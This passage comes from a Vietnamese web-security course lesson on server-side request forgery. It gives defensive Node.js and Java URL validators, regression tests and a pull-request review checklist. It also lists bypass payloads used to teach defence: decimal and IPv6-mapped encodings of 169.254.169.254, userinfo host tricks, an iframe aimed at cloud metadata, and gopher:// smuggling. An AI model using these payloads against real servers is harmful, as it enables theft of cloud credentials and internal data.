  return true; <span class="tok-comment">// Fail-closed: đầu vào lạ thì chặn mặc định</span>
}

export async function validateAndPinTarget(rawUrl, options = {}) {
  const {
    allowedProtocols = new Set(['https:']),
    allowedPorts = new Set([443]),
    allowedHosts = null,
    resolveHost = (hostname) =&gt; dns.lookup(hostname, { all: true, verbatim: true }),
  } = options;

  let parsed;
  try { parsed = new URL(rawUrl); } catch {
    throw new SsrfBlockedError('INVALID_URL', 'Invalid URL syntax: ' + rawUrl);
  }
  if (!allowedProtocols.has(parsed.protocol)) {
    throw new SsrfBlockedError('PROTOCOL_NOT_ALLOWED', 'Protocol not allowed: ' + parsed.protocol);
  }
  if (parsed.username || parsed.password) {
    throw new SsrfBlockedError('CREDENTIALS_IN_URL', 'Embedded userinfo (user:pass@) is forbidden');
  }
  const hostname = parsed.hostname.toLowerCase().replace(/^&#92;[|&#92;]$/g, '');
  const port = parsed.port ? Number(parsed.port) : parsed.protocol === 'https:' ? 443 : 80;
  if (!allowedPorts.has(port)) throw new SsrfBlockedError('PORT_NOT_ALLOWED', 'Port not allowed: ' + port);
  if (allowedHosts &amp;&amp; !allowedHosts.has(hostname)) {
    throw new SsrfBlockedError('HOST_NOT_ALLOWLISTED', 'Host not in allowlist: ' + hostname);
  }

  const ipVersion = net.isIP(hostname);
  const records = ipVersion ? [{ address: hostname, family: ipVersion }] : await resolveHost(hostname);
  if (!Array.isArray(records) || records.length === 0) {
    throw new SsrfBlockedError('DNS_EMPTY', 'DNS returned no records for ' + hostname);
  }
  for (const rec of records) {
    if (isBlockedIp(rec.address)) {
      throw new SsrfBlockedError('BLOCKED_IP_RANGE', 'Resolved IP ' + rec.address + ' for ' + hostname + ' is in a blocked private/metadata range');
    }
  }
  <span class="tok-comment">// Ghim IP đầu tiên đã kiểm duyệt để socket chiều đi không tra DNS lại (chặn DNS rebinding)</span>
  return { parsed, hostname, port, pinned: records[0] };
}
<span class="tok-comment">// safeFetch() nối validateAndPinTarget() vào https.request({ lookup: ... }), chặn 3xx redirect,</span>
<span class="tok-comment">// ép timeoutMs + maxBytes, và để sẵn vị trí TODO cho bài tập kiểm tra danh sách trắng Content-Type.</span></code></pre>
<p>Output chạy thật từ lệnh <code>node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code>:</p>
<div class="out">PASS  | 1. Allowlisted partner (pinned public IP)
      -&gt; HTTP 200 (pinned 93.184.216.34) body={"partner":"docs.partner.example","title":"Lab B301 Safety Rules"}
BLOCK | 2. Cloud Metadata IP (169.254.169.254)
      -&gt; [BLOCKED_IP_RANGE] Resolved IP 169.254.169.254 for 169.254.169.254 is in a blocked private/metadata range
BLOCK | 3. Decimal IP bypass (2130706433)
      -&gt; [BLOCKED_IP_RANGE] Resolved IP 127.0.0.1 for 127.0.0.1 is in a blocked private/metadata range
BLOCK | 4. IPv4-mapped IPv6 ([::ffff:169.254.169.254])
      -&gt; [BLOCKED_IP_RANGE] Resolved IP ::ffff:a9fe:a9fe for ::ffff:a9fe:a9fe is in a blocked private/metadata range
BLOCK | 5. file:// scheme injection
      -&gt; [PROTOCOL_NOT_ALLOWED] Protocol not allowed: file:
BLOCK | 6. Non-allowlisted Redis port (6379)
      -&gt; [PORT_NOT_ALLOWED] Port not allowed: 6379
BLOCK | 7. Domain resolving to Cloud IMDS IP
      -&gt; [BLOCKED_IP_RANGE] Resolved IP 169.254.169.254 for evil-rebind.example is in a blocked private/metadata range
BLOCK | 8. HTTP 302 redirect to metadata
      -&gt; [REDIRECT_BLOCKED] Redirect (302 -&gt; http://169.254.169.254/latest/meta-data/) is blocked</div>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật đang chạy production:</strong> Trong sổ lỗi nội bộ của dự án (mục 02/07/2026), các lời gọi từ trình duyệt tới API bên thứ ba GIPHY đã được chuyển sang đi qua một tuyến proxy ở backend (<code>/api/v1/gifs</code> trong <code>src/routes/gifs.routes.ts</code>) để khoá API nằm an toàn ở biến môi trường máy chủ thay vì lộ ra mã frontend. Đó là kiến trúc đúng — <em>với điều kiện tuyến proxy ghi cứng địa chỉ gốc của đối tác</em> và chỉ chuyển tiếp tham số tìm kiếm đã kiểm duyệt, tuyệt đối không bao giờ nhận một URL đích tuỳ ý từ client! Tương tự, một mục khác trong cùng sổ lỗi (14/11/2026, về kiểm tra tải file lên) cũng rút ra nguyên tắc kiến trúc rất đáng nhớ cho bài này: mọi đường đưa tệp từ ngoài vào hệ thống — bao gồm cả đường "nhập từ URL" — đều phải đi qua chung một chốt kiểm tập trung (kiểm SSRF trước, rồi kiểm kiểu tệp thật và kích thước ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</div>

<h3>5. Trên Node.js (Express &amp; lab curl cục bộ) — và Bên Spring Boot (Java)</h3>
<p>Gắn <code>safeFetch</code> vào một route Express gọn chưa tới hai mươi dòng mã (đoạn minh hoạ Express này không chạy trong bài; cùng hành vi với Demo 3 ở trên):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Tuyến Express minh hoạ (không chạy trong bài; cùng hành vi với Demo 3)</span>
import express from 'express';
import { safeFetch, SsrfBlockedError } from './security/safeFetch.mjs';

const router = express.Router();
const ALLOWED_PREVIEW_HOSTS = new Set(['docs.labflow-partner.example', 'cdn.labflow-partner.example']);

router.post('/api/fetch-preview', async (req, res) =&gt; {
  const { url } = req.body ?? {};
  if (typeof url !== 'string' || url.length &gt; 2048) {
    return res.status(400).json({ error: 'INVALID_URL' });
  }
  try {
    const result = await safeFetch(url, {
      allowedProtocols: new Set(['https:']),
      allowedPorts: new Set([443]),
      allowedHosts: ALLOWED_PREVIEW_HOSTS, <span class="tok-comment">// Chỉ bỏ dòng này khi bắt buộc hỗ trợ URL công khai bất kỳ</span>
      timeoutMs: 2500,
      maxBytes: 64 * 1024,
    });
    return res.json({ status: result.status, preview: result.body.slice(0, 300) });
  } catch (err) {
    if (err instanceof SsrfBlockedError) {
      <span class="tok-comment">// KHÔNG trả IP nội bộ hay chi tiết lỗi TCP ra cho kẻ tấn công!</span>
      return res.status(403).json({ error: 'URL_NOT_ALLOWED' });
    }
    return res.status(502).json({ error: 'UPSTREAM_UNAVAILABLE' });
  }
});</code></pre>
<p>Chú ý một chi tiết bảo mật rất tinh tế trong khối <code>catch</code> trên: chỉ trả về mã lỗi chung <code>403 URL_NOT_ALLOWED</code> cho client và ghi lý do chi tiết (<code>err.code</code>, IP bị chặn) vào log phía server (Chương 9). Nếu bạn in nguyên thông báo lỗi TCP như <code>ECONNREFUSED 10.0.1.15:6379</code> so với <code>ETIMEDOUT 10.0.1.99:6379</code> ra ngoài, bạn vô tình biến chính bộ xử lý lỗi thành máy quét cổng nội bộ cho kẻ xấu!</p>
<p>Muốn tự tay thử SSRF qua socket HTTP thật với lệnh <code>curl</code> ngay trên laptop? Chạy tệp lab tuỳ chọn <code>node chay/sec-6-1-ssrf/05-lab-http-cuc-bo.mjs</code> — tệp này mở 2 HTTP server hoàn toàn cục bộ trên loopback: <code>127.0.0.1:18561</code> là <strong>app LabFlow có lỗi</strong> (nhận lệnh <code>curl</code> vào <code>POST /api/fetch-preview</code>), còn <code>127.0.0.1:18562</code> là <strong>dịch vụ metadata giả lập</strong> (đích nội bộ bị <code>:18561</code> gọi SSRF tới). Gửi lệnh <code>curl</code> in sẵn trên màn hình vào <code>127.0.0.1:18561/api/fetch-preview</code> để thấy dữ liệu từ <code>:18562</code> bị trả ra ngoài, xong thì bấm <code>Ctrl+C</code> để tắt.</p>

<p><strong>Bên Spring Boot (Java):</strong> Các backend Java thường gọi HTTP bằng <code>RestTemplate</code>, <code>RestClient</code>, <code>WebClient</code> hoặc <code>java.net.http.HttpClient</code> có sẵn trong JDK. Mặc định, Apache HttpClient hay <code>RestTemplate</code> có thể tự động đi theo redirect, và việc kiểm tra <code>InetAddress</code> tách rời trước khi gọi JDK <code>HttpClient</code> hay <code>RestClient</code> vẫn để hở lỗ DNS rebinding trừ khi bạn ghim việc phân giải DNS ngay trong tầng truyền tải của HTTP client (ví dụ dùng <code>DnsResolver</code> tuỳ chỉnh của Apache HttpClient 5 hoặc giao diện <code>Dns</code> của OkHttp). Dưới đây là bộ bảo vệ minh hoạ trên Spring Boot 3 kết hợp <code>HttpClient.Redirect.NEVER</code> (đoạn Java này không chạy trong bài; <strong>chỉ tương đương Demo 3 ở lớp allowlist + tắt tự theo redirect + kiểm dải IP, KHÔNG chống DNS rebinding</strong> vì <code>java.net.http.HttpClient</code> của JDK vẫn tự phân giải DNS lại khi mở kết nối):</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Java 17+ (đoạn minh hoạ — không chạy trong bài)</span>
<span class="tok-comment">// Chỉ tương đương Demo 3 ở lớp allowlist + kiểm dải IP + chặn redirect 3xx; KHÔNG ghim IP chống DNS rebinding!</span>
<span class="tok-comment">// Muốn chống DNS rebinding hoàn toàn trên Java production, dùng Apache HttpClient 5 DnsResolver hoặc egress proxy.</span>
package vn.labflow.security;

import java.net.InetAddress;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Duration;
import java.util.Arrays;
import java.util.Set;
import org.springframework.stereotype.Service;

@Service
public class SafeUrlFetcher {
  private static final Set&lt;String&gt; ALLOWED_HOSTS = Set.of("docs.labflow-partner.example");

  <span class="tok-comment">// TUYỆT ĐỐI không tự động đi theo 3xx (chặn chặng #2; mọi phản hồi 3xx bị từ chối ở dưới)</span>
  private final HttpClient client = HttpClient.newBuilder()
      .followRedirects(HttpClient.Redirect.NEVER)
      .connectTimeout(Duration.ofSeconds(2))
      .build();

  public String fetchAllowedJson(String rawUrl) throws Exception {
    URI uri = URI.create(rawUrl);
    if (!"https".equalsIgnoreCase(uri.getScheme())) throw new SecurityException("HTTPS_ONLY");
    if (uri.getUserInfo() != null) throw new SecurityException("NO_USERINFO");

    String host = uri.getHost() == null ? "" : uri.getHost().toLowerCase();
    int port = uri.getPort() == -1 ? 443 : uri.getPort();
    if (port != 443 || !ALLOWED_HOSTS.contains(host)) throw new SecurityException("HOST_OR_PORT_BLOCKED");

    for (InetAddress addr : InetAddress.getAllByName(host)) {
      if (isBlockedAddress(addr)) throw new SecurityException("PRIVATE_OR_METADATA_IP");
    }

    <span class="tok-comment">// LƯU Ý: JDK HttpClient phân giải DNS lại bên trong send() -&gt; vẫn dính DNS rebinding</span>
    <span class="tok-comment">// nếu cho phép tên miền công khai lạ! Trên production hãy ghim DNS bằng Apache HttpClient 5 DnsResolver.</span>
    HttpRequest req = HttpRequest.newBuilder(uri).timeout(Duration.ofSeconds(3)).GET().build();
    HttpResponse&lt;String&gt; res = client.send(req, HttpResponse.BodyHandlers.ofString());
    if (res.statusCode() &gt;= 300 &amp;&amp; res.statusCode() &lt; 400) throw new SecurityException("REDIRECT_BLOCKED");
    return res.body();
  }

  private boolean isBlockedAddress(InetAddress addr) throws Exception {
    if (addr.isAnyLocalAddress() || addr.isLoopbackAddress() || addr.isLinkLocalAddress()
        || addr.isSiteLocalAddress() || addr.isMulticastAddress()) return true;
    byte[] b = addr.getAddress();
    <span class="tok-comment">// JDK tự đổi IPv4-mapped IPv6 (::ffff:0:0/96) thành Inet4Address 4 byte,</span>
    <span class="tok-comment">// nhưng NAT64 (64:ff9b::/96) vẫn là 16 byte -&gt; bóc 4 byte cuối để kiểm lại theo luật IPv4</span>
    if (b.length == 16 &amp;&amp; (b[0] &amp; 0xFF) == 0x00 &amp;&amp; (b[1] &amp; 0xFF) == 0x64
        &amp;&amp; (b[2] &amp; 0xFF) == 0xFF &amp;&amp; (b[3] &amp; 0xFF) == 0x9B
        &amp;&amp; Arrays.equals(Arrays.copyOfRange(b, 4, 12), new byte[8])) {
      return isBlockedAddress(InetAddress.getByAddress(Arrays.copyOfRange(b, 12, 16)));
    }
    <span class="tok-comment">// Chặn tường minh thêm IPv4 CGNAT 100.64.0.0/10 và IPv6 ULA fc00::/7</span>
    if (b.length == 4 &amp;&amp; (b[0] &amp; 0xFF) == 100 &amp;&amp; ((b[1] &amp; 0xFF) &amp; 0xC0) == 64) return true;
    if (b.length == 16 &amp;&amp; ((b[0] &amp; 0xFE) == 0xFC)) return true;
    return false;
  }
}</code></pre>
<p><em>Giải thích nhanh cú pháp Java:</em> <strong>annotation</strong> (<em>chú thích cấu hình</em>) <code>@Service</code> đăng ký <code>SafeUrlFetcher</code> thành một bean do Spring quản lý để tiêm (<em>inject</em>) vào controller; <code>HttpClient.Redirect.NEVER</code> tắt hẳn cơ chế tự theo 3xx; phép <code>b[0] &amp; 0xFF</code> chuyển kiểu <code>byte</code> <em>có dấu</em> của Java (<code>-128..127</code>) sang số nguyên không dấu <code>0..255</code> để so sánh với <code>100</code> hay <code>169</code> không bị lệch dấu.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Chỉ tin mỗi <code>InetAddress.isSiteLocalAddress()</code> trong Java (hoặc quên tắt redirect ở <code>RestTemplate</code> / Axios).</strong> Trong Java, <code>isSiteLocalAddress()</code> chỉ phủ dải IPv4 RFC 1918 (<code>10/8</code>, <code>172.16/12</code>, <code>192.168/16</code>) chứ <em>không</em> chặn Carrier-Grade NAT (<code>100.64.0.0/10</code> — rất phổ biến trong Kubernetes/Tailscale/mạng chồng cloud), IPv6 Unique Local Address (<code>fc00::/7</code>) hay Cloud Metadata nếu bạn quên gọi thêm <code>isLinkLocalAddress()</code>. Và khi hệ thống phải cho phép tên miền công khai bất kỳ, nhớ rằng <code>java.net.http.HttpClient</code> sẽ phân giải DNS thêm lần nữa lúc mở kết nối — hãy ghép cùng <code>DnsResolver</code> tuỳ chỉnh của Apache HttpClient 5 hoặc một egress proxy riêng để bịt kín DNS rebinding.</p></div>

<h3>6. Góc kẻ xấu: những sự cố SSRF thật chấn động, Blind SSRF, cách phát hiện và bản đồ Chương 6</h3>
<p>SSRF không phải bài tập lý thuyết trên giấy — nó đã gây ra những vụ rò rỉ dữ liệu lớn bậc nhất trong lịch sử bảo mật cloud và doanh nghiệp hiện đại:</p>
<ul>
  <li><strong>Capital One (2019 — SSRF tới AWS EC2 IMDSv1):</strong> Theo công bố chính thức của Capital One năm 2019 và hồ sơ truy tố của Bộ Tư pháp Hoa Kỳ (US DOJ), kẻ tấn công đã khai thác lỗ hổng SSRF trên một tường lửa ứng dụng web (WAF) cấu hình sai chạy trên AWS EC2 để truy vấn dịch vụ siêu dữ liệu <code>169.254.169.254</code> (IMDSv1). Cổng metadata trả về cặp khoá tạm của một IAM Role được cấp quyền quá rộng gắn trên máy ảo đó; kẻ tấn công dùng chính cặp khoá này liệt kê và rút dữ liệu từ các bucket S3 chứa thông tin cá nhân của hơn 100 triệu khách hàng tại Mỹ và Canada. AWS ra mắt <strong>IMDSv2</strong> vào tháng 11/2019, và sự cố này góp phần khiến SSRF được chú ý rộng rãi; tới bản 2021, OWASP đưa SSRF vào <strong>A10:2021</strong> theo kết quả khảo sát cộng đồng (nay gộp vào A01:2025 Broken Access Control).</li>
  <li><strong>Microsoft Exchange Server — ProxyLogon (2021, CVE-2021-26855):</strong> Theo công bố của Microsoft Security Response Center (MSRC) và cơ sở dữ liệu NVD, CVE-2021-26855 là lỗ hổng SSRF không cần đăng nhập (<em>pre-authentication</em>) trong Microsoft Exchange Server. Kẻ tấn công bên ngoài gửi các yêu cầu HTTP đặc biệt khiến Exchange chuyển tiếp thẳng vào dịch vụ backend đặc quyền bên trong nó, sau đó ghép nối với CVE-2021-27065 (ghi tệp tuỳ ý) để đạt được <strong>RCE</strong> (<em>Remote Code Execution — thực thi mã từ xa</em>) trên hàng loạt máy chủ mail tự vận hành trên toàn cầu.</li>
</ul>

<p><strong>Những biến thể SSRF nâng cao bạn cần nhận ra (và rất hay gặp khi phỏng vấn kỹ thuật):</strong></p>
<ul>
  <li><strong>Blind SSRF (SSRF mù):</strong> Server của bạn vẫn đi gọi URL của kẻ xấu (ví dụ khi bắn thông báo webhook hay ghi log URL giới thiệu), nhưng <strong>không bao giờ trả nội dung nhận về</strong> cho kẻ tấn công. Liệu Blind SSRF có vô hại không? <em>Không hề!</em> Kẻ xấu vẫn khai thác theo ba cách: (1) <strong>Xác nhận ngoài luồng (Out-of-Band / OOB)</strong> — trỏ URL về máy chủ DNS/HTTP do chúng kiểm soát (như Burp Collaborator hay <code>interactsh</code>) để xác nhận server có gọi ra ngoài và đọc <code>User-Agent</code>/IP thật; (2) <strong>Quét cổng nội bộ qua thời gian phản hồi</strong> — cổng đóng trả lỗi <code>ECONNREFUSED</code> trong vài mili-giây còn cổng bị tường lửa chặn sẽ treo tới lúc hết timeout; và (3) <strong>Gửi lệnh thay đổi trạng thái mù</strong> — bắn thẳng vào các endpoint quản trị nội bộ không xác thực (như <code>POST http://127.0.0.1:8080/internal/flush-cache</code>, hoặc thậm chí thao tác Elasticsearch/Redis nếu giao thức phi HTTP như <code>gopher://</code> không bị chặn). Vậy <code>gopher://</code> là gì? Đây là một giao thức mạng cũ cho phép kẻ tấn công nhét thẳng chuỗi byte TCP tuỳ ý vào trong URL — đủ để gửi lệnh Redis hay SMTP nguyên bản thẳng tới cổng nội bộ — vì thế việc đặt danh sách trắng chỉ cho phép <code>https:</code> sẽ chặn đứng luôn toàn bộ lớp tấn công này.</li>
  <li><strong>SSRF qua trình duyệt không giao diện (Headless Browser) / trình tạo PDF:</strong> Nếu bạn dùng Puppeteer, Playwright hay <code>wkhtmltopdf</code> để chuyển HTML có chứa đầu vào người dùng thành hoá đơn PDF, kẻ tấn công chỉ cần chèn <code>&lt;iframe src="http://169.254.169.254/latest/meta-data/"&gt;</code> — thế là file PDF xuất ra in nguyên văn khoá Cloud Metadata ngay trên trang 1! Luôn làm sạch HTML (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>), chặn request mạng ngoài luồng trong bộ chặn request của Puppeteer, và chạy worker tạo PDF trong một container cách ly hoàn toàn khỏi metadata và mạng nội bộ.</li>
  <li><strong>Điểm tinh tế trên Container &amp; Kubernetes:</strong> Khi chạy container Docker trên AWS EC2, <code>HttpPutResponseHopLimit</code> thường là <code>1</code> (cần kiểm tra lại theo AMI/launch template vì một số AMI như Amazon Linux 2023 có thể đặt mặc định là <code>2</code>). Khi đặt bằng <code>1</code>, một container nằm sau cầu nối NAT (thêm 1 bước nhảy mạng) thậm chí không thể xin được token IMDSv2, trừ khi quản trị viên chủ động tăng giới hạn bước nhảy lên <code>2</code>. Đừng bao giờ tăng bừa con số này mà không hiểu bán kính ảnh hưởng — trên Kubernetes/EKS, hãy ưu tiên <strong>IRSA</strong> (<em>IAM Roles for Service Accounts</em>) hoặc <strong>EKS Pod Identity</strong> để mỗi pod nhận một IAM role riêng theo quyền tối thiểu, thay vì dùng chung IAM role của cả node EC2 qua IMDS.</li>
</ul>

<p><strong>Cách kỹ sư bảo mật phát hiện và kiểm thử SSRF một cách bài bản:</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Rà soát mọi điểm gọi ra ngoài</span><span class="lz-d">Tìm khắp mã nguồn các hàm <code>fetch(</code>, <code>axios</code>, <code>got</code>, <code>http.request</code>, <code>page.goto</code> của Puppeteer, <code>RestTemplate</code>, <code>WebClient</code>, rồi lần ngược xem có phần nào của URL bắt nguồn từ dữ liệu người dùng không.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm thử thủ công trên lab cục bộ</span><span class="lz-d">Trên môi trường lab của mình, thử IP thập phân/hex/IPv6 loopback, <code>169.254.169.254</code>, giao thức <code>file://</code>, cú pháp <code>user@host</code>, một server cục bộ trả HTTP 302, và đo chênh lệch thời gian cho Blind SSRF.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Công cụ quét SAST &amp; DAST</span><span class="lz-d">Chạy bộ luật SSRF của Semgrep trong CI để bắt sớm lệnh gọi HTTP chưa kiểm duyệt, và quét môi trường staging bằng OWASP ZAP hoặc Burp Collaborator OOB (học chi tiết ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Test hồi quy CI &amp; rà cấu hình Cloud</span><span class="lz-d">Chạy bộ unit test tự động (Demo 4 dưới đây) trên mọi pull request và rà cấu hình Terraform/AWS CLI đảm bảo đã bật <code>HttpTokens=required</code> (IMDSv2) kèm tường lửa chiều đi.</span></div>
</div>

<p><strong>Vị trí của bài này trong bức tranh Chương 6:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle">SSRF — Giả mạo yêu cầu phía máy chủ (Bài này)</div><div class="lz-nsub">Ngăn máy chủ đi lấy hộ Cloud Metadata (<code>169.254.169.254</code>) hay chạm vào dịch vụ mạng nội bộ theo lệnh kẻ tấn công.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Tải file lên an toàn</a></div><div class="lz-nsub">Khi máy chủ nhận tệp (tải trực tiếp hoặc nhập từ URL), kiểm tra chữ ký byte thật, giới hạn dung lượng và lưu trữ an toàn trên R2/S3.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Phân tích nguy hiểm: XML, YAML, deserialize</a></div><div class="lz-nsub">Cách lỗ hổng thực thể ngoài XML (XXE) có thể kích hoạt ngay SSRF từ bên trong trình phân tích XML, cùng phân tích YAML/deserialize không an toàn và lỗ hổng prototype pollution.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Tự gây từ chối dịch vụ trong code của mình</a></div><div class="lz-nsub">Vì sao giới hạn dung lượng phản hồi (<code>maxBytes</code>), timeout và tránh biểu thức chính quy bùng nổ (ReDoS) bảo vệ tính sẵn sàng của server.</div></div></div>
</div>

<h3>7. Khoá chặt bằng bộ test hồi quy SSRF tự động</h3>
<p>Một bản vá bảo mật mà không có <strong>regression test</strong> (<em>test hồi quy — kiểm tra tự động để lỗi cũ không bao giờ quay lại</em>) giống như quả bom hẹn giờ — chỉ cần sáu tháng sau có đồng đội refactor lỡ đổi <code>safeFetch</code> về <code>fetch</code> thường hoặc xoá nhánh kiểm IPv6 là lỗ hổng sống dậy ngay. <strong>Demo 4</strong> (<code>chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code>) dùng trình chạy <code>node:test</code> có sẵn của Node.js (không cần cài gói) để kiểm chứng đủ 8 ranh giới sống còn của SSRF trên từng commit:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</span>
<span class="tok-comment">// Chạy: node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</span>
import assert from 'node:assert/strict';
import test from 'node:test';
import { isBlockedIp, safeFetch, SsrfBlockedError, validateAndPinTarget } from './03-phong-thu-ssrf-chuan-production.mjs';

test('1. Blocks private IPv4, loopback, CGNAT, and cloud metadata 169.254.169.254', () =&gt; {
  for (const ip of ['0.0.0.0', '10.0.0.1', '100.64.0.1', '127.0.0.1', '169.254.169.254', '172.16.0.1', '192.168.1.10']) {
    assert.equal(isBlockedIp(ip), true);
  }
  assert.equal(isBlockedIp('93.184.216.34'), false);
});

test('2. Blocks IPv6 loopback, ULA, link-local, NAT64, and IPv4-mapped IPv6', () =&gt; {
  for (const ip of ['::', '::1', 'fc00::1', 'fe80::1', '::ffff:127.0.0.1', '::ffff:169.254.169.254', '64:ff9b::169.254.169.254']) {
    assert.equal(isBlockedIp(ip), true);
  }
});

test('7. Pins validated IP against DNS rebinding and rejects mixed public+private DNS answers', async () =&gt; {
  let calls = 0;
  const target = await validateAndPinTarget('https://partner.example/data', {
    resolveHost: async () =&gt; {
      calls += 1;
      return [{ address: calls === 1 ? '93.184.216.34' : '169.254.169.254', family: 4 }];
    },
  });
  assert.equal(calls, 1);
  assert.equal(target.pinned.address, '93.184.216.34');
  await assert.rejects(
    () =&gt; validateAndPinTarget('https://dual.example/data', {
      resolveHost: async () =&gt; [{ address: '93.184.216.34', family: 4 }, { address: '10.0.0.5', family: 4 }],
    }),
    (err) =&gt; err instanceof SsrfBlockedError &amp;&amp; err.code === 'BLOCKED_IP_RANGE'
  );
});
<span class="tok-comment">// Xem đủ cả 8 ca test trong chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</span></code></pre>
<p>Output chạy thật từ lệnh <code>node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code>:</p>
<div class="out">✔ 1. Blocks private IPv4, loopback, CGNAT, and cloud metadata 169.254.169.254 (1.018709ms)
✔ 2. Blocks IPv6 loopback, ULA, link-local, NAT64, and IPv4-mapped IPv6 (4.941375ms)
✔ 3. Blocks obfuscated IP encodings (decimal, shorthand, hex, octal) (0.569875ms)
✔ 4. Blocks forbidden protocols and embedded userinfo credentials (0.182084ms)
✔ 5. Enforces hostname allowlist and port allowlist (0.138792ms)
✔ 6. Blocks HTTP 302 redirect to metadata even from an allowlisted host (0.242917ms)
✔ 7. Pins validated IP against DNS rebinding and rejects mixed public+private DNS answers (0.692916ms)
✔ 8. Allows valid allowlisted target and enforces response size cap (maxBytes) (0.265625ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 85.280375</div>

<h3>8. Ở công ty làm thế nào</h3>
<p>Khi bạn rà soát một pull request ở công ty phần mềm (như lúc thực tập OJT hay đi làm backend chính thức), hãy đi qua đủ 6 gạch đầu dòng dưới đây mỗi khi ticket có thêm lời gọi HTTP ra ngoài từ server:</p>
<ol>
  <li><strong>Phản biện thiết kế tính năng trước tiên:</strong> Client có thể gửi một ID hoặc khoá định sẵn thay vì cả URL không? Đừng bao giờ mở cửa nhận URL đầy đủ nếu chỉ cần ghi cứng địa chỉ gốc + tham số đã duyệt là giải quyết xong bài toán.</li>
  <li><strong>Tập trung mọi lời gọi chiều đi về một đầu mối:</strong> Cấm gọi trần <code>fetch(userUrl)</code> / <code>axios.get(userUrl)</code> bằng luật ESLint/Semgrep; buộc mọi lập trình viên đi qua duy nhất một hàm dùng chung đã kiểm duyệt (như <code>safeFetch</code>) có sẵn kiểm giao thức, cổng, ghim IP, cấm redirect, timeout và <code>maxBytes</code>.</li>
  <li><strong>Cách ly luồng gọi URL lạ ở tầng mạng:</strong> Chạy các dịch vụ bắn webhook, lấy link preview hay xuất PDF trong một container/subnet riêng đi qua egress proxy (như Envoy, Squid hay Smokescreen) có tường lửa chặn cứng RFC 1918, loopback và <code>169.254.0.0/16</code>.</li>
  <li><strong>Ép IMDSv2 ngay trong mã hạ tầng (Infrastructure-as-Code):</strong> Trên AWS EC2, cấu hình <code>http_tokens = "required"</code> và <code>http_put_response_hop_limit = 1</code> trong Terraform/CloudFormation, đồng thời gán IAM Role đúng quyền tối thiểu (tuyệt đối không cấp <code>s3:*</code> cho toàn bộ bucket!).</li>
  <li><strong>Áp dụng Zero Trust cho dịch vụ nội bộ:</strong> Không bao giờ để Redis, API quản trị nội bộ hay cổng metrics chạy trần không mật khẩu chỉ vì chúng nằm trong VPC riêng hay mạng Docker.</li>
  <li><strong>Làm sạch thông báo lỗi và nội dung trả về:</strong> Chỉ trả mã lỗi chung (<code>403</code>/<code>502</code>) để không làm lộ IP nội bộ hay lỗi TCP, đồng thời kiểm tra <code>Content-Type</code> của nguồn ngoài trước khi chuyển về trình duyệt (tránh biến proxy của bạn thành cầu nối Stored/Reflected XSS!).</li>
</ol>

<p><strong>Bảng tra nhanh — cách vá tưởng là đủ (NHƯNG VẪN HỞ) đối chiếu với cách làm chuẩn production:</strong></p>
<table>
  <thead>
    <tr>
      <th>Cách vá tưởng đã đủ (VẪN có lỗ hổng)</th>
      <th>Kẻ tấn công vượt qua thế nào</th>
      <th>Cách làm đúng chuẩn production</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Danh sách đen dạng chuỗi chặn <code>127.0.0.1</code>, <code>localhost</code>, <code>169.254.169.254</code></td>
      <td><code>http://2130706433/</code>, <code>http://127.1/</code>, <code>http://2852039166/</code>, <code>http://[::ffff:a9fe:a9fe]/</code></td>
      <td>Phân tích bằng <code>new URL()</code>, phân giải DNS, kiểm tra mọi IPv4/IPv6 với đủ bảng dải CIDR riêng tư/link-local (chặn mặc định khi không chắc)</td>
    </tr>
    <tr>
      <td>Kiểm tên miền bằng <code>url.startsWith('https://partner.example')</code></td>
      <td><code>https://partner.example.evil.com/</code> hoặc <code>https://partner.example@169.254.169.254/</code></td>
      <td>Phân tích bằng <code>new URL()</code>, từ chối <code>username</code>/<code>password</code>, so khớp chính xác <code>parsed.hostname</code> trong một <code>Set</code></td>
    </tr>
    <tr>
      <td>Gọi <code>dns.lookup()</code> kiểm IP trước, rồi gọi <code>fetch(url)</code></td>
      <td>DNS Rebinding (TTL=0 lật IP từ công khai ở lần #1 sang <code>169.254.169.254</code> ở lần kết nối #2)</td>
      <td>Ghim cứng IP đã kiểm duyệt vào socket chiều đi qua <code>lookup</code> / <code>DnsResolver</code> tuỳ chỉnh hoặc dùng egress proxy</td>
    </tr>
    <tr>
      <td>Kiểm tra URL ban đầu (kể cả đã có allowlist tên miền) nhưng giữ nguyên <code>redirect: 'follow'</code></td>
